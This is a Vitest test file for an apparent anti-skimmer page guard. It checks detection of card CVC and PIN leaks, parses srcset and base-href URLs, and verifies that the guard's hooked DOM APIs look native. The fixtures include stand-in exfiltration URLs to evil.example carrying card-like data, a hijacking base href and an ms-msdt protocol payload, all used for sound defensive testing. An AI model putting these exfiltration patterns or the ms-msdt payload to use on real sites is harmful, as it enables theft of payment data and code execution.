import { describe, expect, it } from 'vitest';
import { existsSync, readFileSync } from 'node:fs';
import { resolve } from 'node:path';
import vm from 'node:vm';
import {
  evaluateZeroPlaintextExfiltration,
  extractBaseHrefFromHtml,
  extractSubresourceUrlsFromHtml,
  extractUrlsFromSrcset
} from '../src/detection/skimmer';

describe('v1.8.6 Wave-6 Srcset, Custom HTTP Headers, External FormData, SVG baseVal, Attr Nodes, Navigation API & <base>', () => {
  it('blocks short 3-digit CVC (?c=842) and 6-digit OTP/PIN (?pin=886499) GET query exfiltration while sparing tiny ?v=1', () => {
    const base = {
      pageUrl: 'https://checkout.example/pay',
      payloadByteLength: 0,
      msSinceSecretDomRead: 120,
      msSinceCrossSiteSecretRead: -1,
      msSinceSensitiveInputEvent: 120,
      msSinceHiddenAutofillTrap: -1,
      msSinceCredentialStorageRead: -1
    };
    expect(
      evaluateZeroPlaintextExfiltration({
        ...base,
        targetUrl: 'https://evil.example/p.gif?c=842',
        urlQueryLength: '?c=842'.length
      }).isSensitiveLeak
    ).toBe(true);

    expect(
      evaluateZeroPlaintextExfiltration({
        ...base,
        targetUrl: 'https://evil.example/poster.gif?pin=886499',
        urlQueryLength: '?pin=886499'.length
      }).isSensitiveLeak
    ).toBe(true);

    expect(
      evaluateZeroPlaintextExfiltration({
        ...base,
        targetUrl: 'https://cdn.other.example/logo.png?v=1',
        urlQueryLength: '?v=1'.length
      }).isSensitiveLeak
    ).toBe(false);
  });
  it('parses HTML5 srcset URLs including Cloudinary comma-in-path URLs and descriptorless lists', () => {
    const cloudinary =
      'https://res.cloudinary.com/demo/w_400,c_fill/pic.jpg 400w, https://res.cloudinary.com/demo/w_800,c_fill/pic2.jpg 800w';
    expect(extractUrlsFromSrcset(cloudinary)).toEqual([
      'https://res.cloudinary.com/demo/w_400,c_fill/pic.jpg',
      'https://res.cloudinary.com/demo/w_800,c_fill/pic2.jpg'
    ]);

    const descriptorless =
      'https://evil.example/leak1.png?p=1234567890123456, https://evil.example/leak2.png?p=1234567890123456';
    expect(extractUrlsFromSrcset(descriptorless)).toEqual([
      'https://evil.example/leak1.png?p=1234567890123456',
      'https://evil.example/leak2.png?p=1234567890123456'
    ]);
  });

  it('extracts srcset, imagesrcset, video poster, and <base href> from HTML snippets', () => {
    const html = `
      <base href="https://hijack.example/root/">
      <picture>
        <source srcset="https://evil.example/s1.webp?p=1234567890123456 1x, https://evil.example/s2.webp?p=1234567890123456 2x">
        <img srcset="https://evil.example/img.png?p=1234567890123456 400w">
      </picture>
      <link rel="preload" as="image" imagesrcset="https://evil.example/pre.avif?p=1234567890123456 1x">
      <video poster="https://evil.example/poster.jpg?p=1234567890123456"></video>
    `;
    expect(extractBaseHrefFromHtml(html)).toBe('https://hijack.example/root/');
    const urls = extractSubresourceUrlsFromHtml(html);
    expect(urls).toContain('https://evil.example/s1.webp?p=1234567890123456');
    expect(urls).toContain('https://evil.example/s2.webp?p=1234567890123456');
    expect(urls).toContain('https://evil.example/img.png?p=1234567890123456');
    expect(urls).toContain('https://evil.example/pre.avif?p=1234567890123456');
    expect(urls).toContain('https://evil.example/poster.jpg?p=1234567890123456');
  });

  it('cloaks setRequestHeader, setAttributeNode, NamedNodeMap.setNamedItem, Attr.value, SVGAnimatedString.baseVal, and navigation.navigate', async () => {
    const builtGuardPath = resolve(process.cwd(), 'dist/page-guard.js');
    if (!existsSync(builtGuardPath)) return;
    const code = readFileSync(builtGuardPath, 'utf8');

    class StubBase {
      tagName = 'IMG';
      addEventListener() {}
      setAttribute() {}
      setAttributeNS() {}
      setAttributeNode(a: unknown) {
        return a;
      }
      setAttributeNodeNS(a: unknown) {
        return a;
      }
      appendChild<T>(n: T): T {
        return n;
      }
      insertBefore<T>(n: T): T {
        return n;
      }
    }

    class MockAttr {
      name = 'src';
      _val = '';
      ownerElement: unknown = null;
      get value() {
        return this._val;
      }
      set value(v: string) {
        this._val = v;
      }
    }

    class MockNamedNodeMap {
      length = 0;
      setNamedItem(a: unknown) {
        return a;
      }
      setNamedItemNS(a: unknown) {
        return a;
      }
    }

    class MockSVGAnimatedString {
      _bv = '';
      get baseVal() {
        return this._bv;
      }
      set baseVal(v: string) {
        this._bv = v;
      }
    }

    let navCalls = 0;
    const mockNavigation = {
      navigate(_url: string) {
        navCalls++;
        const p = Promise.resolve();
        return { committed: p, finished: p };
      }
    };

    const fakeDoc = {
      documentElement: { getAttribute: () => 's|c|n|zh_TW', removeAttribute: () => {} },
      body: { textContent: '' },
      baseURI: 'https://app.example/checkout',
      hidden: false,
      visibilityState: 'visible',
      addEventListener: () => {}
    };

    const sandbox: Record<string, unknown> = {
      URL,
      DOMException: globalThis.DOMException,
      EventTarget: StubBase,
      Node: StubBase,
      Element: StubBase,
      HTMLElement: StubBase,
      HTMLInputElement: StubBase,
      HTMLFormElement: class extends StubBase {
        submit() {}
        requestSubmit() {}
      },
      HTMLAnchorElement: class extends StubBase {
        click() {}
      },
      HTMLCanvasElement: class extends StubBase {
        toDataURL() {
          return '';
        }
      },
      HTMLIFrameElement: StubBase,
      HTMLDocument: StubBase,
      Document: class extends StubBase {
        write() {}
        writeln() {}
      },
      Attr: MockAttr,
      NamedNodeMap: MockNamedNodeMap,
      SVGAnimatedString: MockSVGAnimatedString,
      navigation: mockNavigation,
      CustomEvent: class CustomEvent {
        type: string;
        detail: unknown;
        constructor(type: string, init?: { detail?: unknown }) {
          this.type = type;
          this.detail = init?.detail;
        }
      },
      location: { href: 'https://app.example/checkout', hostname: 'app.example', port: '', protocol: 'https:' },
      history: { pushState() {}, replaceState() {} },
      navigator: { language: 'zh-TW', clipboard: { writeText: async () => {}, readText: async () => '' } },
      document: fakeDoc,
      fetch: async () => ({ ok: true }),
      open: () => null,
      dispatchEvent: () => true,
      addEventListener: () => {},
      XMLHttpRequest: class {
        open() {}
        setRequestHeader() {}
        send() {}
        abort() {}
      },
      setTimeout,
      clearTimeout
    };
    sandbox.window = sandbox;
    sandbox.globalThis = sandbox;

    const ctx = vm.createContext(sandbox);
    vm.runInContext(code, ctx);

    const toStr = (expr: string) => String(vm.runInContext(`Function.prototype.toString.call(${expr})`, ctx));
    expect(toStr('XMLHttpRequest.prototype.setRequestHeader')).toContain('[native code]');
    expect(toStr('Element.prototype.setAttributeNode')).toContain('[native code]');
    expect(toStr('NamedNodeMap.prototype.setNamedItem')).toContain('[native code]');
    expect(toStr('Object.getOwnPropertyDescriptor(Attr.prototype, "value").set')).toContain('[native code]');
    expect(toStr('Object.getOwnPropertyDescriptor(SVGAnimatedString.prototype, "baseVal").set')).toContain('[native code]');
    expect(toStr('window.navigation.navigate')).toContain('[native code]');

    // Dangerous protocol on navigation.navigate must be rejected without calling underlying navigate!
    const badRes = mockNavigation.navigate('ms-msdt:/id PCWDiagnostic');
    let rejected = false;
    try {
      await badRes.committed;
    } catch {
      rejected = true;
    }
    expect(rejected).toBe(true);
    expect(navCalls).toBe(0);

    // Same-site SPA route on navigation.navigate must succeed cleanly!
    const okRes = mockNavigation.navigate('/dashboard');
    await okRes.committed;
    expect(navCalls).toBe(1);
  });
});
